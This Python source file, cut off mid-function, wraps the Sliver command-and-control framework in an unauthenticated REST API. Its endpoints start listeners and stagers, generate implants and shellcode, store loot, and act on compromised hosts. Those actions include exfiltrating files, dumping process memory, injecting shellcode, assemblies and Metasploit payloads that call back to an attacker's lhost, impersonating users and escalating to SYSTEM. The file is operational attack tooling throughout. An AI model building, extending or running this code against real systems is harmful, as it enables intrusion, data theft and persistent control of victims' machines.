#!/usr/bin/env python3
"""REST API Server — exposes all 121 implant operation tools as HTTP endpoints.

Usage:
    venv/bin/python3 sliver_web_api.py [--host 0.0.0.0] [--port 8443] [--config /path/to/config.cfg]

All endpoints return JSON.  Implant-scoped endpoints accept ?type=session|beacon (default: session).
Binary payloads are sent/received as base64 in JSON bodies.
"""

import asyncio
import base64
import json
import logging
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "venv", "lib", "python3.13", "site-packages"))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "venv", "lib", "python3.14", "site-packages"))

from datetime import datetime
from typing import Optional

from aiohttp import web
from google.protobuf.json_format import MessageToDict, ParseDict

import sliver
from sliver.protobuf import client_pb2, common_pb2, sliver_pb2

logging.basicConfig(level=logging.INFO, format="%(asctime)s [%(name)s] %(levelname)s: %(message)s")
logger = logging.getLogger("implant-api")

OPERATOR_CONFIG = os.environ.get(
    "OPERATOR_CONFIG",
    os.environ.get("SLIVER_CONFIG", "/home/kaptaan/C2/sliver/profiles/bot-raspi-5_127.0.0.1.cfg"),
)

# ─── Client Singleton ────────────────────────────────────────────────

_client: Optional[sliver.SliverClient] = None


async def _get_client() -> sliver.SliverClient:
    global _client
    if _client is not None:
        try:
            if _client.is_connected():
                return _client
        except Exception:
            pass
    cfg = sliver.SliverClientConfig.parse_config_file(OPERATOR_CONFIG)
    _client = sliver.SliverClient(cfg)
    await _client.connect()
    logger.info("Connected to C2 server")
    return _client


async def _interact(implant_id: str, implant_type: str):
    client = await _get_client()
    if implant_type == "beacon":
        beacon = await client.interact_beacon(implant_id)
        if beacon is None:
            raise ValueError(f"Beacon {implant_id} not found")
        return beacon
    session = await client.interact_session(implant_id)
    if session is None:
        raise ValueError(f"Session {implant_id} not found")
    return session


async def _interact_session(session_id: str):
    client = await _get_client()
    session = await client.interact_session(session_id)
    if session is None:
        raise ValueError(f"Session {session_id} not found")
    return session


async def _interact_beacon(beacon_id: str):
    client = await _get_client()
    beacon = await client.interact_beacon(beacon_id)
    if beacon is None:
        raise ValueError(f"Beacon {beacon_id} not found")
    return beacon


async def _require_wg(implant_id: str, implant_type: str):
    client = await _get_client()
    if implant_type == "session":
        sess = await client.session_by_id(implant_id)
        transport = sess.Transport if sess else ""
    else:
        beacon = await client.beacon_by_id(implant_id)
        transport = beacon.Transport if beacon else ""
    if "wg" not in transport.lower():
        raise ValueError(f"WireGuard tools require a WG transport implant. This implant uses '{transport or 'non-WG'}' transport.")


# ─── Protobuf / Result Helpers ────────────────────────────────────────

def _pb(pb) -> dict:
    if pb is None:
        return {}
    return MessageToDict(pb, preserving_proto_field_name=True, always_print_fields_with_no_presence=True)


def _ts(epoch: int) -> str:
    if epoch <= 0:
        return "never"
    return datetime.utcfromtimestamp(epoch).strftime("%Y-%m-%d %H:%M:%S UTC")


def _is_future(result) -> bool:
    return isinstance(result, asyncio.Future)


def _format_result(result, binary_fields: dict | None = None) -> dict:
    if _is_future(result):
        return {"status": "task_queued", "note": "Beacon task queued. Use GET /api/beacons/{id}/tasks to check results."}
    d = _pb(result)
    if binary_fields:
        for field, encoding in binary_fields.items():
            parts = field.split(".")
            obj = result
            for p in parts:
                obj = getattr(obj, p, None)
                if obj is None:
                    break
            if obj:
                dict_ref = d
                for p in parts[:-1]:
                    dict_ref = dict_ref.get(p, {})
                if encoding == "b64":
                    dict_ref[parts[-1]] = base64.b64encode(obj).decode()
                    dict_ref[f"_{parts[-1]}_size_bytes"] = len(obj)
                elif encoding == "text":
                    try:
                        dict_ref[parts[-1]] = obj.decode("utf-8", errors="replace")
                    except Exception:
                        dict_ref[parts[-1]] = base64.b64encode(obj).decode()
    return d


# ─── Request Helpers ──────────────────────────────────────────────────

async def _json_body(request: web.Request) -> dict:
    if request.content_type == "application/json" and request.can_read_body:
        return await request.json()
    return {}


def _implant_type(request: web.Request) -> str:
    return request.query.get("type", "session")


def _ok(data) -> web.Response:
    return web.json_response(data)


def _err(msg: str, status: int = 400) -> web.Response:
    return web.json_response({"error": msg}, status=status)


def _api_handler(func):
    async def wrapper(request: web.Request) -> web.Response:
        try:
            return await func(request)
        except ValueError as e:
            return _err(str(e), 404)
        except Exception as e:
            logger.exception("API error in %s", func.__name__)
            return _err(f"{type(e).__name__}: {e}", 500)
    return wrapper


# ═══════════════════════════════════════════════════════════════════════
# SERVER MANAGEMENT
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def server_version(request):
    client = await _get_client()
    ver = await client.version()
    return _ok(_pb(ver))


@_api_handler
async def list_operators(request):
    client = await _get_client()
    ops = await client.operators()
    return _ok([_pb(o) for o in ops])


# ═══════════════════════════════════════════════════════════════════════
# SESSIONS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_sessions(request):
    client = await _get_client()
    sessions = await client.sessions()
    results = []
    for s in sessions:
        d = _pb(s)
        d["LastCheckin_str"] = _ts(s.LastCheckin)
        results.append(d)
    return _ok(results)


@_api_handler
async def get_session(request):
    sid = request.match_info["id"]
    client = await _get_client()
    session = await client.session_by_id(sid)
    if session is None:
        return _err(f"Session {sid} not found", 404)
    d = _pb(session)
    d["LastCheckin_str"] = _ts(session.LastCheckin)
    return _ok(d)


@_api_handler
async def rename_session(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    name = body.get("name", "")
    if not name:
        return _err("'name' is required")
    client = await _get_client()
    await client.rename_session(sid, name)
    return _ok({"status": "success", "session_id": sid, "new_name": name})


@_api_handler
async def kill_session(request):
    sid = request.match_info["id"]
    body = await _json_body(request)
    force = body.get("force", False)
    client = await _get_client()
    await client.kill_session(sid, force=force)
    return _ok({"status": "killed", "session_id": sid})


# ═══════════════════════════════════════════════════════════════════════
# BEACONS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_beacons(request):
    client = await _get_client()
    beacons = await client.beacons()
    results = []
    for b in beacons:
        d = _pb(b)
        d["LastCheckin_str"] = _ts(b.LastCheckin)
        results.append(d)
    return _ok(results)


@_api_handler
async def get_beacon(request):
    bid = request.match_info["id"]
    client = await _get_client()
    beacon = await client.beacon_by_id(bid)
    if beacon is None:
        return _err(f"Beacon {bid} not found", 404)
    d = _pb(beacon)
    d["LastCheckin_str"] = _ts(beacon.LastCheckin)
    return _ok(d)


@_api_handler
async def rename_beacon(request):
    bid = request.match_info["id"]
    body = await _json_body(request)
    name = body.get("name", "")
    if not name:
        return _err("'name' is required")
    client = await _get_client()
    await client.rename_beacon(bid, name)
    return _ok({"status": "success", "beacon_id": bid, "new_name": name})


@_api_handler
async def kill_beacon(request):
    bid = request.match_info["id"]
    client = await _get_client()
    await client.kill_beacon(bid)
    return _ok({"status": "removed", "beacon_id": bid})


@_api_handler
async def list_beacon_tasks(request):
    bid = request.match_info["id"]
    client = await _get_client()
    tasks = await client.beacon_tasks(bid)
    return _ok([_pb(t) for t in tasks])


@_api_handler
async def get_beacon_task_content(request):
    task_id = request.match_info["task_id"]
    client = await _get_client()
    task = await client.beacon_task_content(task_id)
    return _ok(_pb(task))


@_api_handler
async def cancel_beacon_task(request):
    task_id = request.match_info["task_id"]
    client = await _get_client()
    task = client_pb2.BeaconTask(ID=task_id)
    result = await client._stub.CancelBeaconTask(task)
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# BEACON <-> SESSION
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def open_session_from_beacon(request):
    bid = request.match_info["id"]
    body = await _json_body(request)
    delay = body.get("delay", 0)
    interactive = await _interact_beacon(bid)
    req = sliver_pb2.OpenSession(Delay=delay)
    result = await interactive._stub.OpenSession(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_format_result(result))


@_api_handler
async def close_interactive_session(request):
    sid = request.match_info["id"]
    client = await _get_client()
    req = sliver_pb2.CloseSession()
    req.Request.SessionID = sid
    req.Request.Timeout = 60
    await client._stub.CloseSession(req)
    return _ok({"status": "closed", "session_id": sid})


# ═══════════════════════════════════════════════════════════════════════
# JOBS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_jobs(request):
    client = await _get_client()
    jobs = await client.jobs()
    return _ok([_pb(j) for j in jobs])


@_api_handler
async def get_job(request):
    jid = int(request.match_info["id"])
    client = await _get_client()
    job = await client.job_by_id(jid)
    if job is None:
        return _err(f"Job {jid} not found", 404)
    return _ok(_pb(job))


@_api_handler
async def kill_job(request):
    jid = int(request.match_info["id"])
    client = await _get_client()
    result = await client.kill_job(jid)
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# LISTENERS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def start_mtls_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_mtls_listener(
        host=body.get("host", "0.0.0.0"),
        port=body.get("port", 8888),
        persistent=body.get("persistent", False),
    )
    return _ok(_pb(result))


@_api_handler
async def start_wg_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_wg_listener(
        tun_ip=body["tun_ip"],
        port=body.get("port", 53),
        n_port=body.get("n_port", 8888),
        key_port=body.get("key_port", 1337),
        persistent=body.get("persistent", False),
    )
    return _ok(_pb(result))


@_api_handler
async def start_dns_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_dns_listener(
        domains=body["domains"],
        host=body.get("host", "0.0.0.0"),
        port=body.get("port", 53),
        canaries=body.get("canaries", True),
        persistent=body.get("persistent", False),
        enforce_otp=body.get("enforce_otp", True),
    )
    return _ok(_pb(result))


@_api_handler
async def start_http_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_http_listener(
        host=body.get("host", "0.0.0.0"),
        port=body.get("port", 80),
        website=body.get("website", ""),
        domain=body.get("domain", ""),
        persistent=body.get("persistent", False),
    )
    return _ok(_pb(result))


@_api_handler
async def start_https_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_https_listener(
        host=body.get("host", "0.0.0.0"),
        port=body.get("port", 443),
        website=body.get("website", ""),
        domain=body.get("domain", ""),
        acme=body.get("acme", False),
        persistent=body.get("persistent", False),
        enforce_otp=body.get("enforce_otp", True),
        randomize_jarm=body.get("randomize_jarm", True),
        long_poll_timeout=body.get("long_poll_timeout", 1),
        long_poll_jitter=body.get("long_poll_jitter", 2),
    )
    return _ok(_pb(result))


@_api_handler
async def start_tcp_stager_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_tcp_stager_listener(
        body["host"], body["port"], base64.b64decode(body["data_b64"])
    )
    return _ok(_pb(result))


@_api_handler
async def start_http_stager_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_http_stager_listener(
        body["host"], body["port"], base64.b64decode(body["data_b64"])
    )
    return _ok(_pb(result))


@_api_handler
async def start_https_stager_listener(request):
    body = await _json_body(request)
    client = await _get_client()
    result = await client.start_https_stager_listener(
        body["host"], body["port"], base64.b64decode(body["data_b64"]),
        cert=b"", key=b"", acme=body.get("acme", False),
    )
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT GENERATION & BUILDS
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def generate_implant(request):
    body = await _json_body(request)
    client = await _get_client()
    cfg = body.get("config", body)
    for c2 in cfg.get("C2", []):
        if c2.get("URL") and not c2.get("Options"):
            c2["Options"] = c2.pop("URL")
    if isinstance(cfg.get("Format"), str):
        fmt_map = {"SHARED_LIB": 0, "SHELLCODE": 1, "EXECUTABLE": 2, "SERVICE": 3, "EXTERNAL": 4}
        cfg["Format"] = fmt_map.get(cfg["Format"].upper(), 2)
    config = ParseDict(cfg, client_pb2.ImplantConfig())
    result = await client.generate_implant(config)
    d = _pb(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = base64.b64encode(result.File.Data).decode()
        d["File"]["_size_bytes"] = len(result.File.Data)
    return _ok(d)


@_api_handler
async def regenerate_implant(request):
    body = await _json_body(request)
    name = body.get("implant_name", "")
    if not name:
        return _err("'implant_name' is required")
    client = await _get_client()
    result = await client.regenerate_implant(name)
    d = _pb(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = base64.b64encode(result.File.Data).decode()
        d["File"]["_size_bytes"] = len(result.File.Data)
    return _ok(d)


@_api_handler
async def list_implant_builds(request):
    client = await _get_client()
    builds = await client.implant_builds()
    results = {}
    for name, config in builds.items():
        results[name] = _pb(config)
    return _ok(results)


@_api_handler
async def delete_implant_build(request):
    name = request.match_info["name"]
    client = await _get_client()
    builds = await client.implant_builds()
    if name not in builds:
        return _err(f"Build '{name}' not found. Available: {list(builds.keys())}", 404)
    await client.delete_implant_build(name)
    return _ok({"status": "deleted", "implant_name": name})


@_api_handler
async def list_canaries(request):
    client = await _get_client()
    canaries = await client.canaries()
    return _ok([_pb(c) for c in canaries])


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT PROFILES
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_implant_profiles(request):
    client = await _get_client()
    profiles = await client.implant_profiles()
    return _ok([_pb(p) for p in profiles])


@_api_handler
async def save_implant_profile(request):
    body = await _json_body(request)
    client = await _get_client()
    profile = ParseDict(body, client_pb2.ImplantProfile())
    result = await client.save_implant_profile(profile)
    return _ok(_pb(result))


@_api_handler
async def delete_implant_profile(request):
    name = request.match_info["name"]
    client = await _get_client()
    profiles = await client.implant_profiles()
    if not any(p.Name == name for p in profiles):
        return _err(f"Profile '{name}' not found", 404)
    await client.delete_implant_profile(name)
    return _ok({"status": "deleted", "profile_name": name})


# ═══════════════════════════════════════════════════════════════════════
# WIREGUARD (SERVER-LEVEL)
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def generate_wg_client_config(request):
    client = await _get_client()
    result = await client.generate_wg_client_config()
    return _ok(_pb(result))


@_api_handler
async def generate_unique_wg_ip(request):
    client = await _get_client()
    result = await client.generate_wg_ip()
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# MSF / SHELLCODE
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def generate_msf_stager(request):
    body = await _json_body(request)
    client = await _get_client()
    proto_map = {"TCP": client_pb2.TCP, "HTTP": client_pb2.HTTP, "HTTPS": client_pb2.HTTPS}
    result = await client.generate_msf_stager(
        arch=body["arch"], format=body["format"],
        host=body["host"], port=body["port"], os=body["os_target"],
        protocol=proto_map.get(body.get("protocol", "TCP").upper(), client_pb2.TCP),
        badchars=body.get("badchars"),
    )
    d = _pb(result)
    if result.Data:
        d["Data"] = base64.b64encode(result.Data).decode()
    return _ok(d)


@_api_handler
async def generate_shellcode(request):
    body = await _json_body(request)
    raw = base64.b64decode(body["data_b64"])
    if len(raw) < 64 or raw[:2] != b"MZ":
        return _err("Data is not a valid PE/DLL binary (missing MZ header)")
    client = await _get_client()
    result = await client.shellcode(
        data=raw, function_name=body["function_name"],
        arguments=body.get("arguments", ""),
    )
    d = _pb(result)
    if result.Data:
        d["Data"] = base64.b64encode(result.Data).decode()
    return _ok(d)


@_api_handler
async def get_compiler_info(request):
    client = await _get_client()
    result = await client._stub.GetCompiler(common_pb2.Empty())
    return _ok(_pb(result))


@_api_handler
async def list_shellcode_encoders(request):
    client = await _get_client()
    result = await client._stub.ShellcodeEncoderMap(common_pb2.Empty())
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# WEBSITES
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_websites(request):
    client = await _get_client()
    websites = await client.websites()
    return _ok([_pb(w) for w in websites])


@_api_handler
async def get_website(request):
    name = request.match_info["name"]
    client = await _get_client()
    result = await client._stub.Website(client_pb2.Website(Name=name))
    return _ok(_pb(result))


@_api_handler
async def remove_website(request):
    name = request.match_info["name"]
    client = await _get_client()
    await client.remove_website(name)
    return _ok({"status": "removed", "name": name})


@_api_handler
async def add_website_content(request):
    name = request.match_info["name"]
    body = await _json_body(request)
    client = await _get_client()
    result = await client.add_website_content(
        name=name, web_path=body["web_path"],
        content_type=body["content_type"],
        content=base64.b64decode(body["content_b64"]),
    )
    return _ok(_pb(result))


@_api_handler
async def update_website_content(request):
    name = request.match_info["name"]
    body = await _json_body(request)
    client = await _get_client()
    result = await client.update_website_content(
        name=name, web_path=body["web_path"],
        content_type=body["content_type"],
        content=base64.b64decode(body["content_b64"]),
    )
    return _ok(_pb(result))


@_api_handler
async def remove_website_content(request):
    name = request.match_info["name"]
    body = await _json_body(request)
    client = await _get_client()
    result = await client.remove_website_content(name=name, paths=body["paths"])
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# HOSTS & IOCs
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_hosts(request):
    client = await _get_client()
    result = await client._stub.Hosts(common_pb2.Empty())
    return _ok(_pb(result))


@_api_handler
async def get_host(request):
    hid = request.match_info["id"]
    client = await _get_client()
    result = await client._stub.Host(client_pb2.Host(HostUUID=hid))
    return _ok(_pb(result))


@_api_handler
async def remove_host(request):
    hid = request.match_info["id"]
    client = await _get_client()
    await client._stub.HostRm(client_pb2.Host(HostUUID=hid))
    return _ok({"status": "removed", "host_id": hid})


@_api_handler
async def remove_host_ioc(request):
    ioc_id = request.match_info["ioc_id"]
    client = await _get_client()
    await client._stub.HostIOCRm(client_pb2.IOC(ID=ioc_id))
    return _ok({"status": "removed", "ioc_id": ioc_id})


# ═══════════════════════════════════════════════════════════════════════
# LOOT
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def list_loot(request):
    client = await _get_client()
    result = await client._stub.LootAll(common_pb2.Empty())
    return _ok(_pb(result))


@_api_handler
async def add_loot(request):
    body = await _json_body(request)
    client = await _get_client()
    loot = client_pb2.Loot(
        Name=body["name"],
        Type=body.get("loot_type", 1),
        CredentialType=body.get("credential_type", 0),
        FileType=body.get("file_type", 0),
    )
    if body.get("file_name"):
        loot.File.Name = body["file_name"]
    if body.get("data_b64"):
        loot.File.Data = base64.b64decode(body["data_b64"])
    result = await client._stub.LootAdd(loot)
    return _ok(_pb(result))


@_api_handler
async def remove_loot(request):
    lid = request.match_info["id"]
    client = await _get_client()
    await client._stub.LootRm(client_pb2.Loot(LootID=lid))
    return _ok({"status": "removed", "loot_id": lid})


@_api_handler
async def get_loot_content(request):
    lid = request.match_info["id"]
    client = await _get_client()
    result = await client._stub.LootContent(client_pb2.Loot(LootID=lid))
    d = _pb(result)
    if result.File and result.File.Data:
        d["File"]["Data"] = base64.b64encode(result.File.Data).decode()
    return _ok(d)


# ═══════════════════════════════════════════════════════════════════════
# MONITORING
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def monitor_start(request):
    client = await _get_client()
    result = await client._stub.MonitorStart(common_pb2.Empty())
    return _ok(_pb(result))


@_api_handler
async def monitor_stop(request):
    client = await _get_client()
    await client._stub.MonitorStop(common_pb2.Empty())
    return _ok({"status": "stopped"})


# ═══════════════════════════════════════════════════════════════════════
# PIVOTS (SERVER-LEVEL)
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def pivot_graph(request):
    client = await _get_client()
    result = await client._stub.PivotGraph(common_pb2.Empty())
    return _ok(_pb(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — FILE SYSTEM
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_ls(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    path = request.query.get("path", ".")
    interactive = await _interact(iid, itype)
    result = await interactive.ls(path)
    return _ok(_format_result(result))


@_api_handler
async def implant_cd(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.cd(body["path"])
    return _ok(_format_result(result))


@_api_handler
async def implant_pwd(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.pwd()
    return _ok(_format_result(result))


@_api_handler
async def implant_mkdir(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.mkdir(body["path"])
    return _ok(_format_result(result))


@_api_handler
async def implant_rm(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.rm(
        body["path"],
        recursive=body.get("recursive", False),
        force=body.get("force", False),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_mv(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    mv_req = sliver_pb2.MvReq(Src=body["src"], Dst=body["dst"])
    req = interactive._request(mv_req)
    result = await interactive._stub.Mv(req, timeout=interactive.timeout)
    return _ok(_pb(result))


@_api_handler
async def implant_download(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.download(
        body["remote_path"], recurse=body.get("recurse", False)
    )
    return _ok(_format_result(result, {"Data": "b64"}))


@_api_handler
async def implant_upload(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    raw = base64.b64decode(body["data_b64"])
    remote_path = body["remote_path"]
    is_ioc = body.get("is_ioc", False)
    overwrite = body.get("overwrite", True)
    chunk_size = body.get("chunk_size", 786432)

    if overwrite:
        try:
            await interactive.execute("/bin/rm", ["-f", remote_path], True)
        except Exception:
            pass

    if len(raw) <= chunk_size or itype == "beacon":
        result = await interactive.upload(remote_path, raw, is_ioc=is_ioc)
        return _ok(_format_result(result))

    import hashlib
    chunks = [raw[i:i + chunk_size] for i in range(0, len(raw), chunk_size)]
    tag = hashlib.md5(remote_path.encode()).hexdigest()[:8]
    prefix = f"/tmp/.xfr_{tag}_"
    results = []

    try:
        await interactive.execute("/bin/rm", ["-f"] + [f"{prefix}{i:04d}" for i in range(len(chunks))], True)
    except Exception:
        pass

    for i, chunk in enumerate(chunks):
        chunk_path = f"{prefix}{i:04d}"
        await interactive.upload(chunk_path, chunk, is_ioc=False)
        results.append({"chunk": i, "path": chunk_path, "size": len(chunk), "status": "ok"})
        if i < len(chunks) - 1:
            await asyncio.sleep(2)

    reassemble_cmd = f'cat {prefix}* > "{remote_path}" && rm -f {prefix}*'
    await interactive.execute("/bin/sh", ["-c", reassemble_cmd], True)

    return _ok({
        "status": "uploaded",
        "remote_path": remote_path,
        "total_size": len(raw),
        "chunks": len(chunks),
        "chunk_details": results,
    })


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — PROCESSES
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_ps(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    processes = await interactive.ps()
    return _ok(_format_result(processes) if _is_future(processes) else [_pb(p) for p in processes])


@_api_handler
async def implant_terminate(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.terminate(body["pid"], force=body.get("force", False))
    return _ok(_format_result(result))


@_api_handler
async def implant_process_dump(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.process_dump(body["pid"])
    return _ok(_format_result(result, {"Data": "b64"}))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — NETWORK
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_ifconfig(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.ifconfig()
    return _ok(_format_result(result))


@_api_handler
async def implant_netstat(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.netstat(
        tcp=request.query.get("tcp", "true").lower() == "true",
        udp=request.query.get("udp", "true").lower() == "true",
        ipv4=request.query.get("ipv4", "true").lower() == "true",
        ipv6=request.query.get("ipv6", "true").lower() == "true",
        listening=request.query.get("listening", "true").lower() == "true",
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_ping(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.ping()
    return _ok(_format_result(result))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — EXECUTION
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_execute(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    args = body.get("args", [])
    if isinstance(args, str):
        import shlex
        args = shlex.split(args)
    result = await interactive.execute(body["exe"], args, output=body.get("output", True))
    return _ok(_format_result(result, {"Stdout": "text", "Stderr": "text"}))


@_api_handler
async def implant_execute_windows(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    req = sliver_pb2.ExecuteWindowsReq(
        Path=body["exe"], Args=body.get("args", ""),
        Output=body.get("output", True),
        UseToken=body.get("use_token", False),
        PPid=body.get("ppid", 0),
    )
    result = await interactive._stub.ExecuteWindows(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_format_result(result, {"Stdout": "text", "Stderr": "text"}))


@_api_handler
async def implant_execute_shellcode(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.execute_shellcode(
        data=base64.b64decode(body["data_b64"]),
        rwx=body["rwx"], pid=body["pid"],
        encoder=body.get("encoder", ""),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_execute_assembly(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.execute_assembly(
        assembly=base64.b64decode(body["assembly_b64"]),
        arguments=body.get("arguments", ""),
        process=body.get("process", ""),
        is_dll=body.get("is_dll", False),
        arch=body.get("arch", "x64"),
        class_name=body.get("class_name", ""),
        method=body.get("method", ""),
        app_domain=body.get("app_domain", ""),
    )
    return _ok(_format_result(result, {"Output": "text"}))


@_api_handler
async def implant_sideload(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.sideload(
        data=base64.b64decode(body["data_b64"]),
        process_name=body["process_name"],
        arguments=body.get("arguments", ""),
        entry_point=body.get("entry_point", ""),
        kill=body.get("kill", False),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_spawn_dll(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.spawn_dll(
        data=base64.b64decode(body["data_b64"]),
        process_name=body["process_name"],
        arguments=body.get("arguments", ""),
        entry_point=body.get("entry_point", ""),
        kill=body.get("kill", False),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_msf(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    await interactive.msf(
        payload=body["payload"], lhost=body["lhost"], lport=body["lport"],
        encoder=body.get("encoder", ""), iterations=body.get("iterations", 1),
    )
    return _ok({"status": "executed"})


@_api_handler
async def implant_msf_remote(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    await interactive.msf_remote(
        payload=body["payload"], lhost=body["lhost"], lport=body["lport"],
        encoder=body.get("encoder", ""), iterations=body.get("iterations", 1),
        pid=body["pid"],
    )
    return _ok({"status": "executed"})


@_api_handler
async def implant_migrate(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    config = ParseDict(body["config"], client_pb2.ImplantConfig())
    result = await interactive.migrate(pid=body["pid"], config=config)
    return _ok(_format_result(result))


@_api_handler
async def implant_run_as(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.run_as(
        username=body["username"], process_name=body["process_name"],
        args=body.get("args", ""),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_run_ssh_command(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    priv_key = base64.b64decode(body["priv_key_b64"]) if body.get("priv_key_b64") else b""
    req = sliver_pb2.SSHCommandReq(
        Hostname=body["hostname"], Port=body.get("port", 22),
        Command=body["command"], Username=body["username"],
        Password=body.get("password", ""), PrivKey=priv_key,
    )
    result = await interactive._stub.RunSSHCommand(
        interactive._request(req), timeout=interactive.timeout
    )
    return _ok(_format_result(result, {"Stdout": "text", "Stderr": "text"}))


# ═══════════════════════════════════════════════════════════════════════
# IMPLANT — PRIVILEGES (WINDOWS)
# ═══════════════════════════════════════════════════════════════════════

@_api_handler
async def implant_impersonate(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.impersonate(body["username"])
    return _ok(_format_result(result))


@_api_handler
async def implant_revert_to_self(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    interactive = await _interact(iid, itype)
    result = await interactive.revert_to_self()
    return _ok(_format_result(result))


@_api_handler
async def implant_make_token(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    result = await interactive.make_token(
        username=body["username"], password=body["password"],
        domain=body.get("domain", ""),
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_get_system(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
    body = await _json_body(request)
    interactive = await _interact(iid, itype)
    config = ParseDict(body["config"], client_pb2.ImplantConfig())
    result = await interactive.get_system(
        hosting_process=body["hosting_process"], config=config
    )
    return _ok(_format_result(result))


@_api_handler
async def implant_get_privs(request):
    iid = request.match_info["id"]
    itype = _implant_type(request)
